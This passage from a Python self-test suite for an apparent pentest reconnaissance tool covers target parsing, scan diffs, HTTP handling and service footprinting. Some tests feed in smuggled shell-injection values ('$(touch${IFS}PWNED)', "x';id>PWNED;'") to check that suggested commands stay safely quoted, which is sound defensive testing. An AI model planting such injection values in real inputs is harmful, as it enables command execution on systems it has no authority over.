"""palantir_selftest.py — cuerpo de `palantir --selftest` (desde v2.32.0, punto #7 de la
revisión interna: esta función ocupaba ~9.3k líneas, el 29% de palantir.py, DENTRO del propio
módulo instalado). Se extrajo aquí para aligerar palantir.py; el --selftest sigue funcionando
exactamente igual porque palantir.py la carga con
    exec(compile(<este fichero>, ..., "exec"), vars(palantir))
en vez de un `import` normal: así la función `_selftest_impl` que define este fichero queda con
el MISMO __globals__ que si siguiera viviendo dentro de palantir.py. Es relevante porque buena
parte de los tests mockean medio centenar de funciones con `globals()["nombre"] = fake` (p. ej.
`globals()["run_capture"] = ...`) — con un `import palantir_selftest` normal esos monkeypatches
escribirían en EL namespace de este fichero, no en el de palantir, y los tests no probarían nada
real. No se ejecuta nada al cargarse (ni un print): todo vive dentro de `_selftest_impl()`, que
palantir.py llama perezosamente SOLO cuando se pasa --selftest (`python3 palantir.py` sin esa
flag nunca paga el coste de leer/compilar/exec estas ~9.9k líneas).

Este fichero por sí solo NO es un módulo autocontenido: usa cientos de nombres (funciones,
constantes, clases) que solo existen en el namespace de palantir.py en tiempo de ejecución — por
eso linters/type-checkers lo tratan aparte (ver pyproject.toml: ruff per-file-ignores F821/F401,
mypy ignore_errors) en vez de pedirle las mismas garantías estáticas que a un módulo normal."""

def _selftest_nucleo():
    """Regresiones de ciclo del run: --jobs, Ctrl-C, --diff, --targets, .palantirrc, searchsploit."""
    import contextlib
    import io
    import tempfile

    def _quiet(fn, *a, **k):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
            return fn(*a, **k), buf.getvalue()

    @contextlib.contextmanager
    def _patched(**fakes):
        saved = {k: globals()[k] for k in fakes if k in globals()}
        globals().update(fakes)
        try:
            yield
        finally:
            globals().update(saved)

    @contextlib.contextmanager
    def _fake_main(*argv, **fakes):
        """main() sin nmap, sin ~/.palantirrc y sin preflight; restaura todo lo que main toca."""
        names = ("RESUME", "SNMP_WORDLIST", "NIKTO", "CMS_SCAN", "CRAWL", "CONNECT", "NUCLEI", "SPIDER",
                 "SPIDER_PATTERN", "TUNNEL", "USERENUM_WORDLIST", "NO_USERENUM", "SPRAY_PASSWORDS",
                 "SHOW_SECRETS", "VERBOSE", "LOOT", "LOOT_MAX_MB", "FUZZ_BUDGET_S")
        flags = {n: globals()[n] for n in names}
        real = sys.argv, sys.stdout, sys.stderr, shutil.which
        sys.argv = ["palantir", *argv]
        shutil.which = lambda n, *a, **k: f"/usr/bin/{n}"
        base = {"_load_rc_args": lambda path=None: [], "preflight": lambda *a, **k: True,
                "is_root": lambda: False}
        try:
            with _patched(**{**base, **fakes}):
                yield
        finally:
            sys.argv, sys.stdout, sys.stderr, shutil.which = real
            globals().update(flags)
            for ev in (globals().get("_ABORT"), _FUZZ_STOP):
                if ev is not None:
                    ev.clear()

    with tempfile.TemporaryDirectory() as _td:
        td = Path(_td)

        # nucleo-1: con --jobs, tras el Ctrl-C no se lanza nada y se espera a los hilos antes de salir
        started, log, index = threading.Barrier(3), [], []

        def _guarded_jobs(ip, name, args, folder=None):
            started.wait(2)
            ev = globals().get("_ABORT")
            if ev is None or not ev.wait(2):
                log.append("sin aviso de aborto")
                return True
            for launch in (run, run_capture):
                try:
                    launch(["palantir-selftest-no-existe"])
                    log.append("lanzado tras abortar")
                except KeyboardInterrupt:
                    pass
            time.sleep(0.05)
            log.append("fin")
            raise KeyboardInterrupt        # como _run_one_guarded tras guardar el parcial

        def _ctrl_c(futs):
            started.wait(2)
            raise KeyboardInterrupt

        real_ac = concurrent.futures.as_completed
        with _fake_main("127.0.0.1-2", "--jobs", "2", "-o", str(td / "j"),
                        _run_one_guarded=_guarded_jobs, write_index=index.append):
            concurrent.futures.as_completed = _ctrl_c
            try:
                rc, _out = _quiet(main)
            finally:
                concurrent.futures.as_completed = real_ac
            seen = list(log)
        time.sleep(0.1)
        assert rc == 130 and seen == ["fin", "fin"], (rc, seen, log)
        assert len(index) == 1, index     # nucleo-8 (rama --jobs)

        # nucleo-8: Ctrl-C en el segundo objetivo deja índice de lo ya escaneado
        done, index = [], []

        def _guarded_seq(ip, name, args, folder=None):
            if done:
                raise KeyboardInterrupt
            done.append(ip)
            return True
        with _fake_main("127.0.0.1-2", "-o", str(td / "s"),
                        _run_one_guarded=_guarded_seq, write_index=index.append):
            rc, _out = _quiet(main)
        assert rc == 130 and len(index) == 1, (rc, index)

        # nucleo-5 / nucleo-6: comentarios en línea, BOM y UTF-16 en --targets; --diff con bytes raros
        assert _quiet(expand_targets, ["127.0.0.1 # dc01"])[0] == [("127.0.0.1", "")]
        assert _quiet(expand_targets, ["\ufeff127.0.0.1"])[0] == [("127.0.0.1", "")]
        tf, got = td / "t.txt", []
        for enc in ("utf-8-sig", "utf-16"):
            tf.write_bytes("127.0.0.1 # dc01\r\n# nota\r\n127.0.0.2\r\n".encode(enc))
            got.clear()
            with _fake_main("--targets", str(tf), "-o", str(td / "t"), write_index=lambda o: None,
                            _run_one_guarded=lambda ip, name, a, folder=None: got.append((ip, name)) or True):
                rc, _out = _quiet(main)
            assert rc == 0 and got == [("127.0.0.1", ""), ("127.0.0.2", "")], (enc, rc, got, _out)
        tf.write_bytes(b"\xff\x00basura")
        data, why = _diff_load(str(tf))
        assert data is None and "no pude leer" in why, why
        tf.write_bytes(b"127.0.0.1\n\xff\n")
        with _fake_main("--targets", str(tf), "-o", str(td / "t"), write_index=lambda o: None,
                        _run_one_guarded=lambda *a, **k: True):
            assert _quiet(main)[0] == 0

        # nucleo-4: '#' dentro de comillas o pegado a palabra no es comentario; un rc roto se ve
        rc_file = td / "rc"
        rc_file.write_bytes("--spray 'Verano2024#'  # it's x\n-p Pa#ss\n--stealth # no\n'#abc'\n"
                            .encode("utf-8-sig"))
        assert _load_rc_args(rc_file) == ["--spray", "Verano2024#", "-p", "Pa#ss", "--stealth", "#abc"]
        for bad in (b"--stealth\n-p 'secreto\n", b"--stealth\n\xff\n"):
            rc_file.write_bytes(bad)
            try:
                _load_rc_args(rc_file)
                raise AssertionError("un rc roto se aceptó a medias")
            except ValueError as e:
                assert "línea 2" in str(e) and "secreto" not in str(e), e
        real_load = _load_rc_args
        with _fake_main("127.0.0.1", "-o", str(td / "rc_out"), _load_rc_args=lambda: real_load(rc_file)):
            rc, _out = _quiet(main)
        assert rc == 1 and "línea 2" in _out, (rc, _out)

        # nucleo-2: searchsploit que falla no es «sin coincidencias»
        js = '{"RESULTS_EXPLOIT": [{"Title": "X RCE", "EDB-ID": "1"}]}'
        for res, ok in (((None, ""), False), ((2, "database missing"), False), ((0, "no json"), False),
                        ((0, "aviso {x}\n" + js + "\ngrep: warning"), True), ((2, js), True)):
            with _patched(run_capture=lambda *a, _r=res, **k: _r):
                hits = searchsploit_one("x")
            assert (hits is not None and len(hits) == 1) if ok else hits is None, (res, hits)
        svc = {"port": 80, "proto": "tcp", "name": "http", "product": "Apache httpd", "version": "2.4.49",
               "scripts": {}}
        with _patched(have=lambda n: True, searchsploit_one=lambda t: None):
            rows, _out = _quiet(vuln_search, [svc])
        assert rows[0].get("failed") and "sin coincidencias" not in _quiet(render_vulns, rows)[1]
        # web-11: sin searchsploit (None) las rebajas no revientan
        _downgrade_wrong_product_exploits(None, "Samba")
        _downgrade_old_samba_exploits(None, (4, 1, 0))

        # run_one de punta a punta con la red simulada (nucleo-2, web-11, nucleo-3)
        def _run(outdir, **over):
            args = _build_argparser().parse_args(["10.9.9.9", "-o", str(outdir), "--no-creds", "--no-fuzz"])
            args._noninteractive = True
            fakes = dict(fast_ports=lambda *a, **k: [22], grab_all_banners=lambda *a, **k: None,
                         deep_scan=lambda *a, **k: {"ports": [dict(svc, port=22, extrainfo="", banner="",
                                                                   tunnel="", state="open")], "host": {}},
                         footprint_services=lambda *a, **k: ([], {}), primary_web_ports=lambda i, w, h=(): (w, {}, []),
                         udp_scan=lambda *a, **k: [], maybe_add_hosts=lambda *a, **k: None,
                         chown_dirs=lambda *a: None, chown_results=lambda *a: None,
                         _make_hostname_symlinks=lambda *a, **k: None, is_root=lambda: False)
            old_log = _commands_log()
            try:
                with _patched(**{**fakes, **over}):
                    _ret, out = _quiet(run_one, "10.9.9.9", "", args)
            finally:
                _set_commands_log(old_log)
                _TLS.nmap_problems = {}
            return json.loads((Path(outdir) / "10.9.9.9" / "findings.json").read_text()), out

        d, _out = _run(td / "ss", have=lambda n: True, searchsploit_one=lambda t: None)
        assert "searchsploit" not in d["phases_done"], d["phases_done"]
        assert any("searchsploit FALLÓ" in f["text"] for fp in d["footprints"]
                   for f in [{"text": x[1]} for x in fp["findings"]]), d["footprints"]
        d, out = _run(td / "noss", have=lambda n: False)
        assert "searchsploit" not in d["phases_done"] and "falló" not in out and "no está instalado" in out, out
        # el fallo de UDP no lleva severidad 'media': --diff lo sabe por la clave 'incomplete'
        def _udp_cut(*a, **k):
            _TLS.nmap_problems["udp"] = "timeout"
            return []
        d, _out = _run(td / "udp", have=lambda n: False, is_root=lambda: True, udp_scan=_udp_cut)
        assert any("UDP" in x for x in d.get("incomplete", [])), d.get("incomplete")

        # nucleo-3 / informe-2: un run incompleto no «resuelve» nada
        full = {"target": "10.0.0.1", "phases_done": ["footprint", "searchsploit"], "posture": {"score": 59},
                "ports": [{"port": 22, "proto": "tcp", "name": "ssh"}, {"port": 80, "proto": "tcp", "name": "http"}],
                "findings": [{"sev": "critica", "text": "EternalBlue"}], "footprints": []}
        empty = dict(full, ports=[{"port": 22, "proto": "tcp", "name": ""}], findings=[], posture={"score": 100})
        (td / "a.json").write_text(json.dumps(full))
        media = [{"phase": "scanmeta", "findings": [["media", "Escaneo: la Fase 2 NO terminó limpia"]]}]
        for mark in ({"preliminary": True}, {"last_run_failed": {"reason": "x"}}, {"footprints": media},
                     {"incomplete": ["udp"]}, {"phases_done": ["footprint"]}):
            (td / "b.json").write_text(json.dumps(dict(empty, **mark)))
            _rc, out = _quiet(_run_diff, str(td / "a.json"), str(td / "b.json"))
            assert "INCOMPLETO" in out and "no comprobado" in out, (mark, out)
            assert "resuelto /" not in out and "(menos expuesto)" not in out, (mark, out)
            assert _diff_scans(full, dict(empty, **mark))["ports_changed"] == [], mark
        (td / "b.json").write_text(json.dumps(dict(empty, footprints=[
            {"phase": "coverage", "findings": [["info", "No se lanzó nikto"]]}])))
        _rc, out = _quiet(_run_diff, str(td / "a.json"), str(td / "b.json"))
        assert "INCOMPLETO" not in out and "resuelto /" in out and "(menos expuesto)" in out, out
        one = {"findings": [{"sev": "info", "text": "AD (cred alice): sin bloqueo"}]}
        two = {"findings": [{"sev": "info", "text": "AD (cred alice, bob): sin bloqueo"}]}
        assert _diff_is_empty(_diff_scans(one, two))

        # informe-7: el índice ordena por gravedad y marca los preliminares
        for name, sevs, prelim in (("ruido", ["info"] * 40, False), ("grave", ["critica"], False),
                                   ("cortado", [], True)):
            (td / "idx" / name).mkdir(parents=True)
            (td / "idx" / name / "findings.json").write_text(json.dumps(
                {"target": name, "preliminary": prelim, "findings": [{"sev": s} for s in sevs]}))
        _quiet(write_index, str(td / "idx"))
        page = (td / "idx" / "index.html").read_text()
        assert page.index("grave/report.html") < page.index("ruido/report.html"), page
        assert "preliminar (sin terminar)" in page and "sin hallazgos todavía" in page

        # nucleo-7: un fast.xml completo cuenta como escaneo previo, y el Ctrl-C sugiere --resume
        base = td / "n7"
        (base / "nmap").mkdir(parents=True)
        fast = base / "nmap" / "fast.xml"
        xml = ('<?xml version="1.0"?><nmaprun><host><ports><port protocol="tcp" portid="22"><state state="open"/>'
               '</port></ports></host><runstats><finished exit="success"/></runstats></nmaprun>')
        args = _build_argparser().parse_args(["10.9.9.9"])
        args._noninteractive = True
        for text, warned in ((xml, True), (xml[:80], False)):
            fast.write_text(text)
            ok, out = _quiet(_confirm_fresh_scan_overwrite, base, args)
            assert ok and ("--resume" in out) is warned, (text, out)
        fast.write_text(xml)
        _TLS.on_interrupt = None
        _rc, out = _quiet(_save_partial, base, None, "interrumpido con Ctrl-C")
        assert "--resume" in out, out


def _selftest_web():
    """Regresiones de peticiones HTTP propias, ffuf, vhosts y análisis de JavaScript."""
    import contextlib
    import gzip
    import io
    import socketserver
    import tempfile

    # --crawl: el regex de parámetros en .js era cúbico (8 KB de data-URI colgaban la fase) y los de
    # email/comentarios, cuadráticos.
    _t0 = time.monotonic()
    for _blob in ("a" * 65536, "http://" + "a" * 65536, ".php" * 16384):
        assert _extract_js_params(_blob) == []
    for _blob in ("a" * 65536, "<!--" * 16384, "<!--{" + ":" * 65536 + "-->"):
        assert _extract_emails_comments(_blob)[0] == []
    assert time.monotonic() - _t0 < 1.5
    assert _extract_js_params(r'u="https:\/\/x.htb\/a.php?id=1";v="api/v.asp?q="') == [("/a.php", "id"), ("api/v.asp", "q")]
    assert _extract_js_params('n="http://x.htb/index.php?referer="') == [("/index.php", "referer")]
    assert _extract_emails_comments("<!--a--> x@y.htb <!--\nb--> <!-- sin cerrar") == (["x@y.htb"], ["a", "b"])

    # _http_get contra un servidor raro de verdad (127.0.0.1)
    _hits = []
    _stop = threading.Event()

    def _resp(body=b"", status=b"200 OK", extra=b""):
        return b"HTTP/1.1 " + status + b"\r\n" + extra + b"Content-Length: %d\r\n\r\n" % len(body) + body
    _cut = b"Transfer-Encoding: chunked\r\n\r\n3\r\nabc\r\n9\r\nde"
    _routes = {
        "/cut200": b"HTTP/1.1 200 OK\r\n" + _cut,
        "/cut404": b"HTTP/1.1 404 Not Found\r\n" + _cut,
        "/junk": b"SSH-2.0-OpenSSH_9.6\r\n",
        "/many": _resp(extra=b"".join(b"X-%d: 1\r\n" % i for i in range(150))),
        "/gz": _resp(gzip.compress(b"ref: refs/heads/main\n"), extra=b"Content-Encoding: gzip\r\n"),
        "/fakegz": _resp(b"texto plano", extra=b"Content-Encoding: gzip\r\n"),
        "/cookies": _resp(extra=b"Set-Cookie: auth=JWT\r\nSet-Cookie: lang=es\r\n"),
        "/same": _resp(status=b"302 Found", extra=b"Location: /cookies\r\n"),
    }

    class _Handler(socketserver.StreamRequestHandler):
        def handle(self):
            path = self.rfile.readline().split()[1].decode()
            while self.rfile.readline().strip():
                pass
            _hits.append(path)
            with contextlib.suppress(OSError):
                if path == "/drip":
                    self.wfile.write(b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\n\r\n")
                    _end = time.monotonic() + 3                 # tope: el código viejo no debe colgar el test
                    while time.monotonic() < _end and not _stop.wait(0.02):
                        self.wfile.write(b"x")
                elif path == "/away":
                    port = self.server.server_address[1]
                    self.wfile.write(_resp(status=b"302 Found",
                                           extra=b"Location: http://127.0.0.2:%d/x\r\n" % port))
                else:
                    self.wfile.write(_routes[path])

    class _Server(socketserver.ThreadingTCPServer):
        daemon_threads = True

        def handle_error(self, request, client_address):
            pass
    _srv = _Server(("127.0.0.1", 0), _Handler)
    threading.Thread(target=_srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
    _proxies = {k: os.environ.pop(k) for k in list(os.environ) if k.lower().endswith("_proxy")}
    _real_dl = globals().get("_HTTP_DEADLINE_MIN")
    globals()["_HTTP_DEADLINE_MIN"] = 0.3
    try:
        _u = f"http://127.0.0.1:{_srv.server_address[1]}"
        for _path, _code in (("/cut200", 200), ("/cut404", 404)):
            _st, _hd, _body = _http_get(_u + _path)
            assert (_st, _body) == (_code, "abcde"), (_path, _st, _body)
        assert _http_get(_u + "/junk") == (None, {}, "")
        assert _http_get(_u + "/many") == (None, {}, "")
        assert _http_get(_u + "/a b")[0] is None                       # InvalidURL
        assert _http_get_auth(_u + "/junk", "a", "b") == (None, "")
        assert _http_get(_u + "/gz")[2] == "ref: refs/heads/main\n"
        assert _http_get(_u + "/fakegz")[2] == "texto plano"
        assert _http_get(_u + "/cookies")[1]["set-cookie"] == "auth=JWT\nlang=es"
        assert _http_get(_u + "/same")[1]["set-cookie"].startswith("auth=")   # mismo host: se sigue
        _st, _hd, _ = _http_get(_u + "/away")                          # otro host: se devuelve el 30x
        assert _st == 302 and _hd["location"].startswith("http://127.0.0.2:"), (_st, _hd)
        _t0 = time.monotonic()
        _st, _hd, _body = _http_get(_u + "/drip", timeout=0.15)        # SSE/goteo: plazo total
        assert time.monotonic() - _t0 < 1.5 and _st == 200 and _body.startswith("x") and _hd.get(":truncated")
    finally:
        _stop.set()
        _srv.shutdown()
        _srv.server_close()
        globals()["_HTTP_DEADLINE_MIN"] = _real_dl
        os.environ.update(_proxies)

    _names = ("_http_get", "have", "run_capture", "_nse_for", "_host_ips", "run_ffuf", "_vhost_sig")
    _saved = {n: globals()[n] for n in _names}
    _web = {"port": 80, "name": "http", "tunnel": "", "product": "", "version": "", "extrainfo": "", "scripts": {}}
    _calls = []

    def _fake_web(root, other=(404, {}, "")):
        def _f(url, *a, **k):
            _calls.append(url)
            return root if url.endswith("/") else other
        return _f
    try:
        globals()["have"] = lambda *_a: False
        globals()["run_capture"] = lambda *a, **k: (1, "")
        globals()["_nse_for"] = lambda *a, **k: []
        globals()["_host_ips"] = lambda name: set()

        def _findings(fake):
            globals()["_http_get"] = fake
            _calls.clear()
            return fp_web_fast("10.0.0.1", _web, [], {}, False)[0]["findings"]
        _fd = _findings(_fake_web((None, {}, ""), (None, {}, "")))
        assert [s for s, t in _fd if "NO comprobados" in t] == ["media"] and len(_calls) == 2, (_fd, _calls)
        _fd = _findings(_fake_web((302, {"location": "http://caja.invalid/"}, "")))
        assert any("caja.invalid" in t and "/etc/hosts" in t for _s, t in _fd), _fd
        assert not any("falta la cabecera" in t or "no respondió" in t for _s, t in _fd), _fd
        # soft-404 / SPA: HTML servido como favicon.ico no da hash
        _fd = _findings(_fake_web((200, {}, ""), (200, {}, "<!DOCTYPE html><p>Page not found")))
        assert not any("favicon" in t for _s, t in _fd), _fd

        def _boom(*a, **k):
            raise RuntimeError("x")
        globals()["_http_get"] = _boom
        assert primary_web_ports("10.0.0.1", [_web]) == ([_web], {}, [])

        # vhost: el comodín que refleja el Host da la misma firma sea cual sea el nombre
        globals()["_http_get"] = lambda url, host=None, **k: (
            (200, {}, "real") if host == "dev.x.htb" else (403, {}, f"Forbidden. Server at {host.upper()} Port 80"))
        _sa, _sb = _vhost_sig("10.0.0.1", _web, "a.x.htb"), _vhost_sig("10.0.0.1", _web, "bbbbbbbb.x.htb")
        assert _sa == _sb != _vhost_sig("10.0.0.1", _web, "dev.x.htb"), (_sa, _sb)
        assert _vhost_sig("10.0.0.1", _web, "a.x.htb", raw=True)[1] != _sa[1]     # '-fs' usa el tamaño real

        # ffuf rc=0 con el objetivo caído o en 429 no es una lista completa
        def _ffuf_ok(url, wl, outfile, scheme, extra, **kw):
            _calls.append(wl)
            kw["info"].update(rc=0, elapsed=1.0, maxtime=600)
            return []
        globals()["run_ffuf"] = _ffuf_ok
        with tempfile.TemporaryDirectory() as _td, contextlib.redirect_stdout(io.StringIO()):
            _out = Path(_td) / "ffuf_80_root_a.json"
            for _code, _needle, _runs in ((200, "", 2), (429, "429", 2), (None, "dejó de responder", 1)):
                globals()["_http_get"] = lambda *a, _c=_code, **k: (_c, {}, "")
                _calls.clear()
                _pl = []
                fuzz_dirs("10.0.0.1", _web, ["/x/a.txt", "/x/b.txt"], None, Path(_td), partial=_pl)
                assert len(_calls) == _runs and _ffuf_done_path(_out).exists() == (_code == 200), (_code, _calls)
                assert (len(_pl) == 2 and _needle in _pl[0]) if _needle else not _pl, (_code, _pl)
                assert not any("cortada" in x or "presupuesto" in x for x in _pl)
            _vp = []
            assert fuzz_vhost("10.0.0.1", _web, "x.htb", "/x/a.txt", Path(_td), problems=_vp) == []
            assert _vp and "dejó de responder" in _vp[0], _vp
            # red de seguridad: la mayoría del diccionario como «vhost» = comodín no reconocido
            _wl = Path(_td) / "w.txt"
            _wl.write_text("".join(f"h{i}\n" for i in range(30)))
            globals()["run_ffuf"] = lambda *a, **k: [{"host": f"h{i}.x.htb", "status": 200} for i in range(30)]
            globals()["_vhost_sig"] = lambda ip, p, host, **k: (200, 1, host)
            _vp = []
            assert fuzz_vhost("10.0.0.1", _web, "x.htb", str(_wl), Path(_td), problems=_vp) == []
            assert _vp and "comodín" in _vp[0], _vp
    finally:
        globals().update(_saved)

    # sqlmap/dalfox: URLs y nombres de campo del objetivo nunca se evalúan al pegar el comando
    _u1 = "http://10.0.0.1/s?q=$(touch${IFS}PWNED)"
    _u2 = "http://10.0.0.1/s?q=1';touch${IFS}PWNED;'"
    _f1, _csrf = "user$(touch${IFS}PWNED)", "csrf`touch PWNED`"
    _data = f"{_f1}=1&pass=1&{_csrf}=1"
    _forms = [{"action": _u1, "parameters": [_f1, "pass", _csrf]}]
    _cmds = []
    for _urls in ([_u1], [_u2], []):
        _cmds += _sqli_recos(_urls, _forms, [_u1], base_url=_u2)
        _cmds += _dalfox_recos(_urls, _forms, base_url=_u2)
    assert any(shlex.quote(_data) in c for c in _cmds)
    for _c in _cmds:
        _code = _c.split("   #")[0]
        for _h in (_u1, _u2, _data, _csrf):
            _code = _code.replace(shlex.quote(_h), "").replace(shlex.quote(_h)[1:], "")
        assert "PWNED" not in _code, _c
        shlex.split(_c, comments=True)
    assert not any("\n" in c for c in _sqli_recos(["http://x/?a\n=1"], [{"action": "http://x/", "parameters": ["b\nid"]}]))


def _selftest_servicios():
    """Regresiones de footprint de servicios sueltos (FTP, SMTP, SNMP, DNS, X11…) y botín SMB."""
    import argparse
    import ftplib
    import smtplib

    saved = {n: globals()[n] for n in ("run_capture", "have", "nxc_bin", "_ftp_modcopy", "_cc_nxc", "_http_get")}
    ftp0, smtp0 = ftplib.FTP, smtplib.SMTP
    listing, argvs = [], []

    def _fake_run(out):
        def run(cmd, timeout=None, **kw):
            argvs.append(cmd)
            return 0, out(cmd) if callable(out) else out
        return run

    class _Ftp:
        def connect(self, *a, **k): pass
        def getwelcome(self): return "220 ok"
        def login(self, *a): pass
        def set_pasv(self, v): pass
        def retrlines(self, cmd, cb):
            for line in listing:
                cb(line)
        def quit(self): pass

    greet, vrfy = [220], [(252, b"")]

    class _Smtp:
        def __init__(self, *a, **k):
            self.esmtp_features = {}
        def connect(self, ip, port):
            return (greet[0], b"mx")
        def ehlo(self, name):
            self.esmtp_features = {"auth": "PLAIN"}
            return (250, b"")
        def verify(self, user):
            return vrfy[0]
        def quit(self):
            self.esmtp_features = {}              # como smtplib de verdad
        def close(self): pass

    try:
        # sanitize: conserva tildes, quita controles y formato
        assert sanitize("conexión — ñ\t\n") == "conexión — ñ\t\n"
        assert sanitize("a\x1bb\x9bc\u202ed") == "a b c d"

        # FTP: formas de LIST
        unix = "-rw-r--r-- 1 0 0 10 Jan 1 00:00 "
        assert _ftp_list_entry(unix + "my passwords.txt") == ("my passwords.txt", False)
        assert _ftp_list_entry("lrwxrwxrwx 1 0 0 10 Jan  1  2024 id_rsa -> /home/x/.ssh/id_rsa") == ("id_rsa", False)
        assert _ftp_list_entry("lrwxrwxrwx 1 ftp 10 Jan 1 00:00 id_rsa -> /etc/x") == ("id_rsa", False)
        assert _ftp_list_entry("drwxr-xr-x 2 0 0 10 Jan 1 00:00 backup") == ("backup", True)
        assert _ftp_list_entry("01-01-24  10:00AM   1234 my pass db.kdbx") == ("my pass db.kdbx", False)
        assert _ftp_list_entry("01-01-2024  10:00AM  <DIR>  backup") == ("backup", True)
        assert _ftp_list_entry("+i8388621.29609,m824255902,/,\tbackup") == ("backup", False)
        assert _ftp_list_entry("total 12")[0] == ""

        # FTP: el nombre lo pone el servidor y no puede salirse de su argumento
        ftplib.FTP = _Ftp
        globals()["_ftp_modcopy"] = lambda *a: None
        evil = "x';id>PWNED;'.kdbx"
        listing[:] = [unix + evil, "drwxr-xr-x 2 0 0 10 Jan 1 00:00 backup", unix + "-secret"]
        res = fp_ftp("10.0.0.1", [{"port": 21}], [], {}, False)
        cmds = [c for f, cs in res["_cmd_for"].items() for c in cs]
        url = "ftp://anonymous:anonymous@10.0.0.1:21/"
        lex = shlex.shlex(cmds[0], posix=True, punctuation_chars=True)
        lex.whitespace_split, lex.commenters = True, "#"
        assert list(lex) == ["wget", "-O", "./" + evil, url + "x%27%3Bid%3EPWNED%3B%27.kdbx", "&&", "cat", "./" + evil]
        assert shlex.split(cmds[1], comments=True) == ["wget", "-r", url + "backup/"], cmds[1]
        assert shlex.split(cmds[2], comments=True)[-1] == "./-secret", cmds[2]

        # SMTP: AUTH sin STARTTLS (quit() vacía las features), VRFY 550 y saludo que no es 220
        smtplib.SMTP = _Smtp

        def _smtp():
            return fp_smtp("10.0.0.1", [{"port": 25}], [], {}, False)
        assert any(s == "media" and "SIN STARTTLS" in t for s, t in _smtp()["findings"])
        vrfy[0] = (550, b"5.1.1 <root>: User unknown")
        res = _smtp()
        assert any(s == "info" and "VRFY parece operativo" in t for s, t in res["findings"]), res["findings"]
        assert any("-M VRFY" in n for n in res["next"])
        vrfy[0] = (550, b"5.7.1 user unknown: access denied")
        assert not any("VRFY" in t for _s, t in _smtp()["findings"])
        greet[0] = 554
        res = _smtp()
        assert [s["ok"] for s in res["steps"]] == [False] and not res["findings"], res

        # SNMP: '-p' de pidfile/svchost/puerto no es una clave
        def _creds(args):
            globals()["run_capture"] = _fake_run(f'.1.3.6.1.2.1.25.4.2.1.5.1 = STRING: "{args}"\n')
            r = _fp("snmp", "SNMP", [161])
            _snmp_walk_juicy(r, "10.0.0.1", "public")
            return bool(r["findings"])
        for benign in ("-LOw -u Debian-snmp -f -p /run/snmpd.pid", "-k netsvcs -p -s Schedule", "-p 8080"):
            assert not _creds(benign), benign
        for leak in ("-u daniel -p HotelBabylon23", "-u svc -p S3cr3t", "--password=x", "-u a -p 1qaz"):
            assert _creds(leak), leak

        # Cobertura: herramienta ausente ≠ limpio (ledger y HTML)
        blind = {"proto": "redis", "title": "Redis", "ports": [6379], "steps": [], "findings": [],
                 "next": [], "missing": ["redis-cli"]}
        clean = dict(blind, proto="ntp", title="NTP", ports=[123], missing=[],
                     steps=[{"cmd": "x", "ok": True, "output": "", "note": ""}])

        class _Args(argparse.Namespace):
            def __getattr__(self, k):
                return None
        led = _coverage_from_run(_Args(), [], [blind, clean])
        assert any("redis-cli" in t and "Redis" in t and "NTP" not in t for _s, t in led["findings"])
        page, toc = _html_footprint_sections([blind, clean, dict(clean, proto="ssh", title="SSH")])
        assert page.index('id="sec-fp-redis"') < page.index('id="sec-empty"') and "no comprobado" in page
        assert '<span class="tag">NTP, SSH</span>' in page and [t[2] for t in toc] == ["?", 0, 0], toc

        # NFS sin showmount (o sin red) no afirma "sin exports"; 'Program not registered' sí consultó
        globals()["nxc_bin"] = lambda: None
        for present, out, checked in ((False, "", False), (True, "clnt_create: RPC: No route to host", False),
                                      (True, "clnt_create: RPC: Program not registered", True)):
            globals()["have"] = lambda t, p=present: p
            globals()["run_capture"] = lambda cmd, timeout=None, o=out, **kw: (1, o)
            res = fp_nfs("10.0.0.1", [{"port": 2049}], [], {}, False)
            txt = " ".join(t for _s, t in res["findings"])
            assert ("sin exports" in txt) is checked and ("NO comprobados" in txt) is not checked, txt
            assert any("mount -t nfs4" in n for n in res["next"])

        # Finger: frases y la tabla de Cisco no son usuarios
        for noise in ("Nobody is logged in.", "This system does not allow finger requests.", "Access denied.",
                      "  Line    User    Host(s)   Idle\n*  2 vty 0   idle   00:00\n\n  Interface  User  Mode\n"):
            assert _parse_finger_users(noise) == [], noise
        assert _parse_finger_users("Login: john   Name: John Jr.\nnobody pts/0") == ["john", "nobody"]

        # X11/IPP: -Pn, una consulta por display y 'host caído' no es paso bueno
        argvs.clear()
        globals()["run_capture"] = _fake_run("Note: Host seems down.\n0 hosts up")
        res = fp_x11("10.0.0.1", [{"port": 6000}, {"port": 6001}], [], {}, False)
        assert [c[c.index("-p") + 1] for c in argvs] == ["6000", "6001"] and all("-Pn" in c for c in argvs)
        assert [s["ok"] for s in res["steps"]] == [False, False]
        argvs.clear()
        globals()["_http_get"] = lambda *a, **k: (0, {}, "")
        res = fp_ipp("10.0.0.1", [{"port": 631}], [], {}, False)
        assert argvs and all("-Pn" in c for c in argvs) and not any(s["ok"] for s in res["steps"])
        assert all("-Pn" in n for n in res["next"] if "nmap " in n), res["next"]

        # DNS: registros TXT estándar son info; cadenas partidas se unen
        zone = ('corp.htb. 60 IN TXT "v=spf1 -all"\ncorp.htb. 60 IN TXT "HTB{ab" "cd}"\n')
        assert _dns_txt_values(zone.splitlines()) == ["v=spf1 -all", "HTB{abcd}"]
        globals()["run_capture"] = _fake_run(lambda cmd: zone if cmd[1] == "axfr" else "")
        res = _fp("dns", "DNS", [53])
        _dns_axfr_against(res, "corp.htb", "10.0.0.1", [])
        sev = {t.split(": ", 1)[1].split("   #")[0]: s for s, t in res["findings"] if t.startswith("TXT ")}
        assert sev == {"v=spf1 -all": "info", "HTB{abcd}": "alta"}, sev
        assert not any("spf1" in n for n in res["next"])

        # Fase 5c: puerto real en hydra y un solo evil-winrm, con -S en 5986
        globals()["nxc_bin"] = lambda: "nxc"
        globals()["_cc_nxc"] = lambda res, *a, **k: None
        for fn, port, scheme in ((cc_ftp, 2121, "ftp"), (cc_ssh, 2222, "ssh")):
            assert any(f"{scheme}://10.0.0.1:{port} " in n for n in fn("10.0.0.1", [{"port": port}], False)["next"])
        globals()["_cc_nxc"] = lambda res, *a, **k: ("bob", "p'w", "x")
        nxt = [n for n in cc_winrm("10.0.0.1", [{"port": 5986}], False)["next"] if "evil-winrm" in n]
        assert len(nxt) == 1 and " -S " in nxt[0], nxt
        assert shlex.split(nxt[0], comments=True)[-1] == "p'w", nxt

        # Shares SMB: espacios y metacaracteres citados; '..' no puede ser el directorio de botín
        line = "  10   A        1  Mon Jan  1 00:00:00 2024\n"
        globals()["have"] = lambda t: True
